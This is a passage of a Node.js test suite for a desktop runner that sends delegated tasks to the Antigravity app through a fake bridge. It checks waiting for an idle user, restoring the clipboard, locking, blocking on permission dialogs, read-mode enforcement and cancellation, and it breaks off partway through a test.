import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { basename, dirname, join } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import test from 'node:test';

import { acquireLock, runRecordPath } from '../../scripts/desktop.mjs';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..', '..');
const RUNNER = join(ROOT, 'scripts', 'desktop.mjs');
const FAKE = join(ROOT, 'tests', 'fixtures', 'fake-desktop-bridge.mjs');

function git(cwd, ...args) {
  const result = spawnSync('git', ['-c', 'user.email=t@example.com', '-c', 'user.name=t', ...args], { cwd, encoding: 'utf8' });
  assert.equal(result.status, 0, result.stderr);
}

function setup(state = {}, { project = 'ws', projects = [project] } = {}) {
  const cwd = mkdtempSync(join(tmpdir(), 'agybird-dr-ws-'));
  git(cwd, 'init', '-q');
  writeFileSync(join(cwd, 'README.md'), 'hello\n');
  git(cwd, 'add', '.');
  git(cwd, 'commit', '-q', '-m', 'init');
  const projectsDir = mkdtempSync(join(tmpdir(), 'agybird-dr-projects-'));
  projects.forEach((name, index) => {
    writeFileSync(join(projectsDir, `p${index}.json`), JSON.stringify({ id: `p${index}`, name, projectResources: { resources: [{ gitFolder: { folderUri: pathToFileURL(cwd).href } }] } }));
  });
  const stateFile = join(mkdtempSync(join(tmpdir(), 'agybird-dr-fake-')), 'state.json');
  writeFileSync(stateFile, JSON.stringify(state));
  const stateDir = mkdtempSync(join(tmpdir(), 'agybird-dr-state-'));
  const env = {
    ...process.env,
    AGYBIRD_DESKTOP_BRIDGE: FAKE,
    AGYBIRD_FAKE_DESKTOP_STATE: stateFile,
    AGYBIRD_PROJECTS_DIR: projectsDir,
    AGYBIRD_STATE_DIR: stateDir,
    AGYBIRD_DESKTOP_POLL_MS: '10',
  };
  return { cwd, env, stateDir, fake: () => JSON.parse(readFileSync(stateFile, 'utf8')) };
}

function start(context, args = [], prompt = 'Say READY.') {
  const child = spawn(process.execPath, [RUNNER, '--category', 'code', '--cwd', context.cwd, ...args], { env: context.env, stdio: ['pipe', 'pipe', 'pipe'] });
  child.stdin.end(prompt);
  const done = new Promise((resolve) => {
    let stdout = '';
    let stderr = '';
    child.stdout.setEncoding('utf8').on('data', (chunk) => { stdout += chunk; });
    child.stderr.setEncoding('utf8').on('data', (chunk) => { stderr += chunk; });
    child.on('close', (code) => resolve({ code, stderr, envelope: JSON.parse(stdout.trim().split('\n').pop()) }));
  });
  return { child, done };
}

const run = (context, args, prompt) => start(context, args, prompt).done;
const names = (context) => (context.fake().calls ?? []).map((call) => call[0]);

function assertCleanedUp(context) {
  const fake = context.fake();
  assert.equal(fake.clipboard, 'user clipboard', 'clipboard restored');
  assert.equal(fake.frontmost, 'com.example.host', 'frontmost app restored');
  assert.equal(existsSync(join(context.stateDir, 'desktop.lock')), false, 'lock released');
}

test('a read task runs in a new conversation of the workspace project and returns the reply', async () => {
  const context = setup({ runningPolls: 2, reply: 'READY' });
  const { code, envelope } = await run(context);
  assert.equal(code, 0);
  assert.equal(envelope.status, 'success');
  assert.equal(envelope.response, 'READY');
  const { conversation_marker: marker, ...evidence } = envelope.evidence;
  assert.deepEqual(evidence, { transport: 'desktop', app_version: '2.35.2', preset: 'Request Review', session_resumed: false, changed_files: [], project: 'ws', model: 'Gemini 3.8 Flash Medium', branch: null, conversation_title: 'Fake Task - ws - Antigravity' });
  assert.match(marker, /^[0-9a-f]{16}$/);
  const calls = context.fake().calls;
  assert.deepEqual(calls.find((call) => call[0] === 'new-conversation'), ['new-conversation', 'ws']);
  const order = names(context);
  for (const [before, after] of [['front', 'new-conversation'], ['new-conversation', 'paste-input'], ['paste-input', 'restore'], ['restore', 'read-input'], ['read-input', 'send']]) {
    assert.ok(order.indexOf(before) < order.indexOf(after), `${before} before ${after}`);
  }
  assert.ok(!order.includes('answer') && !order.includes('stop'));
  assertCleanedUp(context);
});

test('the app is in front only from the switch to the paste: the read back and Send run behind the user\'s app', async () => {
  const context = setup({ runningPolls: 1 });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success');
  const { calls, frontmostAtCalls } = context.fake();
  const frontAt = (name) => frontmostAtCalls[calls.findIndex((call) => call[0] === name)];
  assert.equal(frontAt('paste-input'), 'com.google.antigravity');
  assert.equal(frontAt('read-input'), 'com.example.host');
  assert.equal(frontAt('send'), 'com.example.host');
  assertCleanedUp(context);
});

test('the switch to the app waits until the keyboard and mouse have been idle for 3 s', async () => {
  const context = setup({ runningPolls: 1, idleSeq: [0.2, 1.5, 2.9, 3.1] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success');
  const order = names(context);
  // The preflight probe reads 0.2 s; the wait reads 1.5, 2.9, then 3.1 s, saves
  // the clipboard and reads 3.1 s once more before the switch.
  assert.equal(order.slice(0, order.indexOf('front')).filter((name) => name === 'probe').length, 5);
  assertCleanedUp(context);
});

test('a user back at the keyboard while the clipboard is saved is waited for again before the switch', async () => {
  // Preflight, then idle, the clipboard saved, busy again at the check before the switch, then idle twice.
  const context = setup({ runningPolls: 1, idleSeq: [60, 60, 0.1, 60, 60] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success');
  const order = names(context);
  const beforeFront = order.slice(0, order.indexOf('front'));
  assert.equal(beforeFront.filter((name) => name === 'clipboard-get').length, 2, 'the clipboard saved again after the wait');
  assert.equal(beforeFront.at(-1), 'probe', 'the last call before the switch checks the user');
  assertCleanedUp(context);
});

test('a mismatched paste is left unsent, not cleared, when the user is back at the Mac', async () => {
  // Preflight, wait and check before the switch idle; busy from the probe before clearing on.
  const context = setup({ paste: 'something else', idleSeq: [60, 60, 60, 0.1] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  const order = names(context);
  assert.ok(!order.includes('clear-input') && !order.includes('send'));
  assert.equal(order.filter((name) => name === 'front').length, 1, 'the app was not brought forward again');
  assert.ok(envelope.warnings.some((warning) => /left unsent/.test(warning)), envelope.warnings.join(' | '));
  assertCleanedUp(context);
});

test('a clipboard restore whose write fails is reported, never taken as restored', async () => {
  const context = setup({ runningPolls: 1, clipboardItems: [{ 'public.utf8-plain-text': 'aGk=' }], restoreFails: true });
  const { envelope } = await run(context);
  assert.ok(envelope.warnings.some((warning) => /clipboard could not be restored/.test(warning)), envelope.warnings.join(' | '));
});

test('an agent question is reported for the user to answer in the app, never as a permission prompt', async () => {
  const context = setup({ dialog: { question: 'Which color do you prefer?', options: ['1 Red', '2 Blue', '3 Other (write your answer)'] } });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'blocked');
  assert.equal(envelope.evidence.blocked_reason, 'agent_question');
  assert.deepEqual(envelope.permission_requests, []);
  assert.deepEqual(envelope.evidence.agent_question.options, ['1 Red', '2 Blue', '3 Other (write your answer)']);
  assert.ok(!names(context).includes('answer') && !names(context).includes('stop'));
  assertCleanedUp(context);
});

test('a switch to the app that leaves it behind ends the run before a conversation opens', async () => {
  const context = setup({ frontFails: true });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /did not come to the front/.test(warning)), envelope.warnings.join(' | '));
  for (const name of ['new-conversation', 'clipboard-set', 'paste-input', 'send']) assert.ok(!names(context).includes(name), `no ${name}`);
  assertCleanedUp(context);
});

test('a paste refused before it pastes leaves no prompt behind and warns of none', async () => {
  const context = setup({ frontLostBeforePaste: true });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  const order = names(context);
  assert.ok(!order.includes('clear-input') && !order.includes('send'));
  assert.equal(order.filter((name) => name === 'paste-input').length, 3, 'three paste attempts in all, then the run stops');
  assert.ok(!envelope.warnings.some((warning) => /left unsent|may still be in the Antigravity app input/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(context.fake().clipboard, 'user clipboard');
});

test('a user who takes the front back before the paste is waited for, and the paste is tried again', async () => {
  const context = setup({ frontLostBeforePaste: 1, runningPolls: 1, reply: 'READY' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(names(context).filter((name) => name === 'paste-input').length, 2);
  assert.equal(context.fake().clipboard, 'user clipboard');
  assert.equal(names(context).filter((name) => name === 'new-conversation').length, 1, 'the same new conversation');
  // The conversation was checked again before the second paste, and the front was left to the user.
  const order = names(context);
  const second = order.lastIndexOf('paste-input');
  const between = order.slice(order.indexOf('paste-input'), second);
  assert.ok(between.includes('snapshot') && between.includes('read-input'));
  assert.ok(between.lastIndexOf('read-input') < between.lastIndexOf('front'), 'checked with the app behind, then brought forward');
  assert.ok(!order.slice(order.indexOf('paste-input'), second).includes('restore'), 'the front stays with the user');
});

// The idle seconds each probe of the run read, in order (idleSeq, the last repeated).
const idleReads = (context, idleSeq) => names(context).filter((name) => name === 'probe').map((_, index) => idleSeq[Math.min(index, idleSeq.length - 1)]);

test('a user back at the Mac during the retry\'s checks is waited for again before the app comes forward', async () => {
  // Preflight, the first wait (probe, clipboard, probe), the retry's wait (a
  // probe), the probe after the checks, then busy at the probe after the
  // clipboard is saved and once more in the wait, then idle.
  const idleSeq = [60, 60, 60, 60, 60, 0.1, 0.1, 60, 60, 60];
  const context = setup({ frontLostBeforePaste: 1, runningPolls: 1, reply: 'READY', idleSeq });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  const order = names(context);
  const idle = idleReads(context, idleSeq);
  // Every switch to the app comes right after a probe that found the user idle.
  order.forEach((name, index) => {
    if (name !== 'front') return;
    assert.equal(order[index - 1], 'probe', `the call before front #${index} checks the user`);
    assert.ok(idle[order.slice(0, index).filter((n) => n === 'probe').length - 1] >= 3, `front #${index} follows an idle reading`);
  });
  const second = order.lastIndexOf('paste-input');
  const retry = order.slice(order.indexOf('paste-input') + 1, second);
  assert.equal(retry.filter((name) => name === 'front').length, 1, 'one switch, only once the user was idle again');
  assert.equal(retry.filter((name) => name === 'read-input').length, 2, 'the checks run again after the second wait');
  assert.equal(order.filter((name) => name === 'paste-input').length, 2);
  assert.equal(context.fake().clipboard, 'user clipboard');
  assert.equal(context.fake().frontmost, 'com.example.other', 'the front goes back to the app the user took it for');
});

test('a user who copies and switches apps during the retry\'s checks gets the newer clipboard and front back', async () => {
  const context = setup({ frontLostBeforePaste: 1, runningPolls: 1, reply: 'READY', userAtChecks: { clipboard: 'copied during the checks', frontmost: 'com.example.third' } });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  const order = names(context);
  const second = order.lastIndexOf('paste-input');
  const retry = order.slice(order.indexOf('paste-input') + 1, second);
  // The clipboard is saved after the checks, between two probes, right before the switch.
  assert.deepEqual(retry.slice(retry.lastIndexOf('read-input') + 1), ['probe', 'clipboard-get', 'probe', 'front', 'clipboard-set']);
  assert.equal(context.fake().clipboard, 'copied during the checks');
  assert.equal(context.fake().frontmost, 'com.example.third', 'the front goes back to the app in front at the last probe');
});

test('a retry check that fails leaves the front and the clipboard to the user', async () => {
  const context = setup({ frontLostBeforePaste: 1, userAtChecks: { composer: 'typed by the user', frontmost: 'com.example.third' } });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  const order = names(context);
  assert.equal(order.filter((name) => name === 'paste-input').length, 1);
  assert.ok(!order.slice(order.indexOf('paste-input')).includes('restore'), 'the front was not moved');
  assert.equal(context.fake().frontmost, 'com.example.third');
  assert.equal(context.fake().clipboard, 'user clipboard');
});

test('a model changed while the run waits to paste again ends the run with nothing pasted again', async () => {
  const context = setup({ frontLostBeforePaste: 1, runningPolls: 1, reply: 'READY', userWhileAway: { model: 'Gemini 4 Argon Medium' } });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.match(envelope.warnings.join(' '), /model changed while the run waited \("Gemini 3\.8 Flash Medium" to "Gemini 4 Argon Medium"\)/);
  const order = names(context);
  assert.equal(order.filter((name) => name === 'paste-input').length, 1, 'no second paste');
  assert.ok(!order.includes('choose-model') && !order.includes('send'));
  assert.equal(context.fake().clipboard, 'user clipboard');
});

test('a branch changed while the run waits to paste again is refused as before the first paste', async () => {
  const context = setup({ frontLostBeforePaste: 1, runningPolls: 1, reply: 'READY', userWhileAway: { branch: 'some-other-branch' } });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.match(envelope.warnings.join(' '), /would work on branch "some-other-branch"/);
  assert.equal(envelope.evidence.branch, 'some-other-branch');
  const order = names(context);
  assert.equal(order.filter((name) => name === 'paste-input').length, 1, 'no second paste');
  assert.ok(!order.includes('send'));
});

test('a quota banner shown while the run waits to paste again blocks model_quota before the paste', async () => {
  const context = setup({ frontLostBeforePaste: 1, runningPolls: 1, reply: 'READY', userWhileAway: { quotaBanner: { text: 'Baseline model quota reached', refresh: '11/29/2026, 1:56:58 AM' } } });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'blocked');
  assert.equal(envelope.evidence.blocked_reason, 'model_quota');
  assert.equal(envelope.evidence.quota_reset, '11/29/2026, 1:56:58 AM');
  const order = names(context);
  assert.equal(order.filter((name) => name === 'paste-input').length, 1, 'no second paste');
  assert.ok(!order.includes('send'));
  assert.equal(context.fake().clipboard, 'user clipboard');
});

test('a user who stays at the Mac after the retry\'s checks blocks the run when the shared wait runs out: no switch, no paste', async () => {
  const context = setup({ frontLostBeforePaste: 1, idleSeq: [60, 60, 60, 60, 60, 0.1] });
  context.env.AGYBIRD_DESKTOP_IDLE_WAIT_MS = '50';
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'blocked');
  assert.equal(envelope.evidence.blocked_reason, 'user_active');
  const order = names(context);
  assert.equal(order.filter((name) => name === 'front').length, 1, 'the app was not brought forward again');
  assert.equal(order.filter((name) => name === 'paste-input').length, 1, 'nothing pasted while the user was active');
  assert.ok(!order.includes('send'));
  assert.equal(context.fake().clipboard, 'user clipboard');
  assert.equal(context.fake().frontmost, 'com.example.other', 'the front stays where the user put it');
  assert.equal(existsSync(join(context.stateDir, 'desktop.lock')), false, 'lock released');
});

test('a user who keeps typing past the wait is never interrupted: blocked, nothing touched', async () => {
  const context = setup({ idleSeq: [0.1] });
  context.env.AGYBIRD_DESKTOP_IDLE_WAIT_MS = '50';
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'blocked');
  assert.equal(envelope.evidence.blocked_reason, 'user_active');
  for (const name of ['front', 'clipboard-get', 'clipboard-set', 'new-conversation']) assert.ok(!names(context).includes(name), `no ${name}`);
  assertCleanedUp(context);
});

test('a locked screen or an app window off the Space shown blocks before the app is switched to', async () => {
  for (const [state, reason] of [[{ locked: true }, 'screen_locked'], [{ onScreen: false }, 'not_on_screen']]) {
    const context = setup(state);
    const { envelope } = await run(context);
    assert.equal(envelope.status, 'blocked');
    assert.equal(envelope.evidence.blocked_reason, reason);
    assert.ok(!names(context).includes('front'), `${reason}: no switch to the app`);
    assertCleanedUp(context);
  }
});

test('a clipboard saved whole is put back whole, with no loss reported', async () => {
  const items = [{ 'public.html': 'PGI+aGk8L2I+', 'public.utf8-plain-text': 'aGk=' }];
  const context = setup({ runningPolls: 1, clipboardOther: true, clipboardItems: items });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success');
  assert.deepEqual(context.fake().restoredItems, items);
  assert.ok(!envelope.warnings.some((warning) => /only its text/.test(warning)), envelope.warnings.join(' | '));
});

test('the prompt pasted is the delegated task, wrapped like the CLI runner\'s', async () => {
  const context = setup();
  assert.equal((await run(context, [], 'Explain README.md.')).envelope.status, 'success');
  const [pasted] = context.fake().clipboardWrites;
  assert.match(pasted, /<agybird_user_task>\nExplain README\.md\.\n<\/agybird_user_task>/);
  assert.match(pasted, /Do not create, edit, move, or delete files/);
});

test('the prompt ends with the run\'s own marker, after any reply instructions, and each run draws a new one', async () => {
  const schema = join(mkdtempSync(join(tmpdir(), 'agybird-dr-schema-')), 'schema.json');
  writeFileSync(schema, JSON.stringify({ type: 'object', required: ['verdict'] }));
  const context = setup({ reply: '```json\n{"verdict": "approve"}\n```' });
  const { envelope } = await run(context, ['--json-schema', schema]);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  const [pasted] = context.fake().clipboardWrites;
  const lines = pasted.split('\n');
  assert.equal(lines.at(-1), `[agybird-run ${envelope.evidence.conversation_marker}]`);
  assert.match(lines.at(-2), /Ignore it/);
  assert.ok(pasted.indexOf('JSON schema') < pasted.indexOf('[agybird-run '), 'the reply contract comes before the marker');
  const again = setup();
  assert.notEqual((await run(again)).envelope.evidence.conversation_marker, envelope.evidence.conversation_marker);
});

test('preflight blocks with a specific reason and leaves no lock', async () => {
  const cases = [
    [{ trusted: false }, {}, 'not_trusted'],
    [{ version: '2.40.0' }, {}, 'unsupported_version'],
    [{ missingLabel: 'Select model' }, {}, 'labels_missing'],
    [{}, { projects: ['ws', 'ws'] }, 'ambiguous_project'],
  ];
  for (const [state, projectOptions, reason] of cases) {
    const context = setup(state, projectOptions);
    const { code, envelope } = await run(context);
    assert.equal(envelope.status, 'blocked', reason);
    assert.equal(envelope.evidence.blocked_reason, reason);
    assert.equal(code, 0, `${reason}: blocked exits 0, as the CLI runner does`);
    assert.ok(!names(context).includes('send'), reason);
    assert.equal(existsSync(join(context.stateDir, 'desktop.lock')), false, reason);
  }
});

const projectFiles = (context) => readdirSync(context.env.AGYBIRD_PROJECTS_DIR).map((entry) => JSON.parse(readFileSync(join(context.env.AGYBIRD_PROJECTS_DIR, entry), 'utf8')));

test('a folder no project points at gets one, named after it, and the next run reuses it', async () => {
  const context = setup({ runningPolls: 1 }, { projects: [] });
  const first = await run(context);
  assert.equal(first.envelope.status, 'success', first.envelope.warnings.join(' | '));
  const name = basename(context.cwd);
  assert.equal(first.envelope.evidence.project_created, true);
  assert.equal(first.envelope.evidence.project, name);
  assert.deepEqual(context.fake().calls.find((call) => call[0] === 'new-conversation'), ['new-conversation', name]);
  const [created] = projectFiles(context);
  assert.equal(created.projectResources.resources[0].gitFolder.folderUri, pathToFileURL(context.cwd).href);
  const second = await run(context);
  assert.equal(second.envelope.evidence.project_created, undefined);
  assert.equal(projectFiles(context).length, 1, 'no second project');
});

test('a new project never takes a name another project has', async () => {
  const context = setup({ runningPolls: 1 }, { projects: [] });
  const name = basename(context.cwd);
  writeFileSync(join(context.env.AGYBIRD_PROJECTS_DIR, 'other.json'), JSON.stringify({ id: 'other', name, projectResources: { resources: [{ gitFolder: { folderUri: 'file:///elsewhere' } }] } }));
  const { envelope } = await run(context);
  assert.equal(envelope.evidence.project, `${name}-2`);
});

test('a linked worktree gets its own project named <repo>-<worktree>', async () => {
  const context = setup({ runningPolls: 1 }, { projects: [] });
  const worktree = join(mkdtempSync(join(tmpdir(), 'agybird-dr-wt-')), 'feature-x');
  git(context.cwd, 'worktree', 'add', '-q', '-b', 'feature-x', worktree);
  const { envelope } = await start({ ...context, cwd: worktree }).done;
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.evidence.project, `${basename(context.cwd)}-feature-x`);
  assert.ok(projectFiles(context).some((project) => project.projectResources.resources[0].gitFolder.folderUri === pathToFileURL(realpathSync(worktree)).href || project.projectResources.resources[0].gitFolder.folderUri === pathToFileURL(worktree).href));
});

test('a created project the app does not list blocks with nothing pasted', async () => {
  const context = setup({ notListed: true }, { projects: [] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'blocked');
  assert.equal(envelope.evidence.blocked_reason, 'project_not_listed');
  assert.ok(!names(context).includes('clipboard-set'));
  assertCleanedUp(context);
});

test('an app version outside the tested range runs when the user confirmed it', async () => {
  const context = setup({ version: '2.40.0' });
  context.env.AGYBIRD_DESKTOP_ALLOW_VERSION = '1';
  assert.equal((await run(context)).envelope.status, 'success');
});

test('another desktop run holding the lock blocks the run', async () => {
  const context = setup();
  writeFileSync(join(context.stateDir, 'desktop.lock'), String(process.pid));
  const { envelope } = await run(context);
  assert.equal(envelope.evidence.blocked_reason, 'locked');
  assert.equal(readFileSync(join(context.stateDir, 'desktop.lock'), 'utf8'), String(process.pid));
});

test('a lock left by a process that is gone is taken over', async () => {
  const context = setup();
  writeFileSync(join(context.stateDir, 'desktop.lock'), '999999999');
  assert.equal((await run(context)).envelope.status, 'success');
});

test('every preset is accepted as it is; Auto and Turbo add a warning', async () => {
  for (const preset of ['Request Review', 'Default', 'Auto', 'Turbo']) {
    const context = setup({ preset });
    const { envelope } = await run(context);
    assert.equal(envelope.status, 'success', preset);
    assert.equal(envelope.evidence.preset, preset);
    const warned = envelope.warnings.some((warning) => /without asking/.test(warning));
    assert.equal(warned, preset === 'Auto' || preset === 'Turbo', preset);
  }
});

test('read mode turns a working-tree change into an error', async () => {
  const context = setup();
  writeFileSync(context.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ onSend: { path: join(context.cwd, 'new.txt'), content: 'x' } }));
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.deepEqual(envelope.evidence.changed_files, ['new.txt']);
  assert.ok(envelope.warnings.some((warning) => /read mode/.test(warning)));
});

test('read mode sees a change to a dirty file past the first 500', async () => {
  const context = setup();
  for (let index = 0; index < 600; index += 1) writeFileSync(join(context.cwd, `f${String(index).padStart(3, '0')}.txt`), 'before\n');
  writeFileSync(context.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ onSend: { path: join(context.cwd, 'f599.txt'), content: 'after\n' } }));
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.deepEqual(envelope.evidence.changed_files, ['f599.txt']);
});

test('write mode reports the files the run changed', async () => {
  const context = setup();
  writeFileSync(context.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ onSend: { path: join(context.cwd, 'README.md'), content: 'changed\n' } }));
  const { envelope } = await run(context, ['--mode', 'write']);
  assert.equal(envelope.status, 'success');
  assert.deepEqual(envelope.evidence.changed_files, ['README.md']);
});

test('a permission dialog yields needs_permission and the run cleans up', async () => {
  const context = setup({ runningPolls: 1, dialog: { question: 'Allow list directory contents?', options: ['1 Yes, allow this time', "2 Yes, and always allow 'ls' in this conversation", "3 Yes, and always allow 'ls'", '4 No (tell the agent what to do instead)'] } });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'needs_permission');
  assert.equal(envelope.permission_requests.length, 1);
  const [request] = envelope.permission_requests;
  assert.equal(request.question, 'Allow list directory contents?');
  assert.equal(request.scope, 'ls');
  assert.equal(request.options.length, 4);
  assert.equal(request.grantable, false);
  assert.ok(!names(context).includes('answer'));
  assertCleanedUp(context);
});

test('a run past its deadline is stopped and reported as an error', async () => {
  const context = setup({ stuck: true });
  const { envelope } = await run(context, ['--timeout', '300ms']);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /timed out/.test(warning)));
  assert.ok(names(context).includes('stop'));
  assert.ok(!names(context).includes('answer'));
  assertCleanedUp(context);
});

test('a paste that reads back differently is cleared and never sent', async () => {
  const context = setup({ paste: 'something else' });
  const { code, envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.equal(code, 1, 'only error exits 1');
  assert.ok(names(context).includes('clear-input'));
  assert.ok(!names(context).includes('send'));
  assertCleanedUp(context);
});

test('SIGTERM stops the run in the app and cleans up', { skip: process.platform === 'win32' }, async () => {
  const context = setup({ stuck: true });
  const { child, done } = start(context);
  // Once the run polls, Send has returned and bound the conversation.
  while (!names(context).slice(names(context).indexOf('send') + 1).includes('snapshot') || !names(context).includes('send')) await new Promise((resolve) => setTimeout(resolve, 20));
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.equal(envelope.status, 'error');
  assert.equal(context.fake().stopped, true);
  assert.ok(envelope.warnings.some((warning) => /cancelled and stopped/.test(warning)));
  assertCleanedUp(context);
});

const waitFor = async (context, command) => {
  while (!names(context).includes(command)) await new Promise((resolve) => setTimeout(resolve, 20));
};
const lockFile = (context) => join(context.stateDir, 'desktop.lock');

test('a SIGTERM before the conversation title is known says stopped only when Stop was pressed', { skip: process.platform === 'win32' }, async () => {
  const context = setup({ stuck: true, sendReturnsNoTitle: true });
  context.env.AGYBIRD_DESKTOP_POLL_MS = '5000';
  const { child, done } = start(context);
  await waitFor(context, 'send');
  await new Promise((resolve) => setTimeout(resolve, 200));
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.equal(envelope.status, 'error');
  assert.notEqual(context.fake().stopped, true, 'Stop was refused in the titled conversation');
  assert.ok(!envelope.warnings.some((warning) => /stopped in the app/.test(warning)), envelope.warnings.join(' | '));
  assert.ok(envelope.warnings.some((warning) => /may still be going/.test(warning)));
  // The app may still run, so the lock stays until the run's deadline.
  assert.equal(JSON.parse(readFileSync(lockFile(context), 'utf8')).app, true);
  assert.equal(context.fake().clipboard, 'user clipboard');
});

test('a bridge failure after Send presses Stop in the run\'s conversation before the lock is released', async () => {
  const context = setup({ stuck: true, failSnapshotAfterSend: true });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.equal(context.fake().stopped, true);
  assert.deepEqual(context.fake().calls.find((call) => call[0] === 'stop'), ['stop', TITLE, envelope.evidence.conversation_marker]);
  assertCleanedUp(context);
});

test('when Stop cannot be pressed after a failure, the run says the app may still run and keeps the lock', async () => {
  const context = setup({ stuck: true, failSnapshotAfterSend: true, stopFails: true });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /may still be going/.test(warning)));
  assert.equal(existsSync(lockFile(context)), true);
  const next = setup();
  next.env.AGYBIRD_STATE_DIR = context.stateDir;
  assert.equal((await run(next)).envelope.evidence.blocked_reason, 'locked');
});

test('a cancel during the paste clears the composer and restores everything without waiting for the paste', { skip: process.platform === 'win32' }, async () => {
  const context = setup({ delays: { 'paste-input': 20_000 } });
  const { child, done } = start(context);
  await waitFor(context, 'paste-input');
  const started = Date.now();
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.ok(Date.now() - started < 10_000, 'the paste was interrupted');
  assert.equal(envelope.status, 'error');
  assert.equal(context.fake().cleared, true);
  assert.ok(!names(context).includes('send'));
  assertCleanedUp(context);
});

test('a cancel during the clipboard restore before Send clears the composer, presses no Stop and frees the lock', { skip: process.platform === 'win32' }, async () => {
  const context = setup({ delays: { 'clipboard-restore': 1_500 } });
  const { child, done } = start(context);
  await waitFor(context, 'clipboard-restore');
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /cancelled before the prompt was sent/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(context.fake().cleared, true, 'the composer was cleared');
  assert.ok(!names(context).includes('send'), 'Send was not pressed');
  assert.ok(!names(context).includes('stop'), 'Stop was not pressed against an unsent conversation');
  assertCleanedUp(context);
});

test('a cancel during a slow restore after the paste leaves the prompt unsent instead of overrunning the grace', { skip: process.platform === 'win32' }, async () => {
  // The restore under way when the signal comes takes about 5 s (each step well
  // inside its 3 s timeout, even on a slow runner); clearing could take 14 s
  // more, past the 18 s budget.
  const context = setup({ delays: { 'clipboard-restore': 2_400, restore: 2_400 } });
  const { child, done } = start(context);
  await waitFor(context, 'clipboard-restore');
  const started = Date.now();
  child.kill('SIGTERM');
  const { envelope } = await done;
  assert.ok(Date.now() - started < 18_000, 'cleanup stayed inside the budget');
  assert.equal(envelope.status, 'error');
  const order = names(context);
  assert.ok(!order.includes('clear-input') && !order.includes('send'));
  assert.ok(envelope.warnings.some((warning) => /too little time left/.test(warning)), envelope.warnings.join(' | '));
  assertCleanedUp(context);
});

test('options the desktop transport cannot honour are refused before the app is touched', async () => {
  for (const args of [['--swarm', '--new-session'], ['--conversation', 'c1']]) {
    const context = setup();
    const { envelope } = await run(context, args);
    assert.equal(envelope.status, 'error', args[0]);
    assert.match(envelope.warnings[0], new RegExp(args[0]));
    assert.equal(context.fake().calls, undefined, args[0]);
  }
});

test('with --json-schema the last fenced JSON block of the reply is the structured output', async () => {
  const context = setup({ reply: 'Findings below.\n```json\n{"verdict": "approve", "findings": []}\n```' });
  const schema = join(mkdtempSync(join(tmpdir(), 'agybird-dr-schema-')), 'schema.json');
  mkdirSync(dirname(schema), { recursive: true });
  writeFileSync(schema, JSON.stringify({ type: 'object', required: ['verdict', 'findings'] }));
  const { envelope } = await run(context, ['--json-schema', schema]);
  assert.equal(envelope.status, 'success');
  assert.deepEqual(envelope.structured_output, { verdict: 'approve', findings: [] });

  const missing = setup({ reply: 'No block here.' });
  assert.equal((await run(missing, ['--json-schema', schema])).envelope.status, 'error');
});

const DIALOG = { question: 'Allow list directory contents?', options: ['1 Yes, allow this time', "2 Yes, and always allow 'ls' in this conversation", "3 Yes, and always allow 'ls'", '4 No (tell the agent what to do instead)'] };
const TITLE = 'Fake Task - ws - Antigravity';
// The marker of the run that asked, and its message as the app shows it.
const NONCE = '0123456789abcdef';
const OWN = `Go on.\n[agybird-run ${NONCE}]`;

test('read mode declines a permission prompt when the run already changed the working tree', async () => {
  const context = setup();
  writeFileSync(context.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ dialog: DIALOG, onSend: { path: join(context.cwd, 'new.txt'), content: 'x' } }));
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.deepEqual(envelope.evidence.changed_files, ['new.txt']);
  assert.deepEqual(envelope.permission_requests, []);
  const answers = context.fake().calls.filter((call) => call[0] === 'answer');
  assert.deepEqual(answers.map((call) => call[1]), ['Skip']);
  assertCleanedUp(context);
});

test('write mode reports what changed before a permission prompt', async () => {
  const context = setup();
